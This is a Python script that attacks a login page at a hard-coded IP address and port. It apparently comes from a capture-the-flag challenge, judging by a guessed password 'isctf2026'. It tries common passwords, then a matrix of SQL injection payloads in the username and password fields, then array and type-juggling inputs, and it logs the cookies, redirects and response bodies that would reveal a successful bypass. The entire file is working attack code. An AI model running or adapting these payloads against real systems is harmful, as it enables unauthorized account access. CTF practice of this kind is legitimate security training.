# -*- coding: utf-8 -*-
"""Login SQLi / auth bypass matrix. Track Set-Cookie, status, body fingerprint."""
import re, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
S0 = requests.Session()
S0.headers.update({"User-Agent": "Mozilla/5.0"})
r = S0.get(BASE + "/login", timeout=20)
BASE_LEN = len(r.text)
print("baseline login page len", BASE_LEN)


def try_login(payloads, label=""):
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0"})
    r = s.post(BASE + "/login", data=payloads, timeout=20, allow_redirects=False)
    sc = r.headers.get("Set-Cookie", "")
    loc = r.headers.get("Location", "")
    body = " ".join(r.text.split())
    mark = ""
    if sc:
        mark = "COOKIE:" + sc[:120]
    if loc:
        mark += " LOC:" + loc
    if "登录失败" in r.text or "错误" in r.text:
        mark += " [ERRTEXT]"
    print("%-52s %s len=%d %s" % (label or str(payloads), r.status_code, len(r.text), mark))
    if r.status_code in (301, 302) or sc:
        print("   BODY:", body[:300])
    return s, r


print("=== obvious creds")
for pw in ("admin", "admin123", "litepress", "LitePress", "123456", "password", "isctf2026", "blueshark"):
    try_login({"user_login": "adm_7f59bf", "user_pass": pw}, "adm_7f59bf/" + pw)

print()
print("=== SQLi in user_login")
pl = [
    ("adm_7f59bf' -- -", "x"),
    ("adm_7f59bf'-- -", "x"),
    ("adm_7f59bf'/*", "x"),
    ("' or 1=1 -- -", "x"),
    ("' or 1=1-- -", "x"),
    ("admin' or '1'='1", "x"),
    ("' or '1'='1' -- -", "x"),
    ("adm_7f59bf' or '1'='1", "x"),
    ("' UNION SELECT 1,'x' -- -", "x"),
    ("\\", "x"),
    ("adm_7f59bf\\", "x"),
    ("adm_7f59bf\" -- -", "x"),
]
for u, p in pl:
    try_login({"user_login": u, "user_pass": p}, "U=" + u)

print()
print("=== SQLi in user_pass")
for p in ("' or '1'='1", "' or 1=1 -- -", "x' or 'x'='x"):
    try_login({"user_login": "adm_7f59bf", "user_pass": p}, "P=" + p)

print()
print("=== arrays / type juggling")
try_login({"user_login[]": "adm_7f59bf", "user_pass": "x"}, "login[]=array")
try_login({"user_login": "adm_7f59bf", "user_pass[]": "x"}, "pass[]=array")
try_login({"user_login[0]": "adm_7f59bf", "user_pass[0]": "x"}, "both arrays")
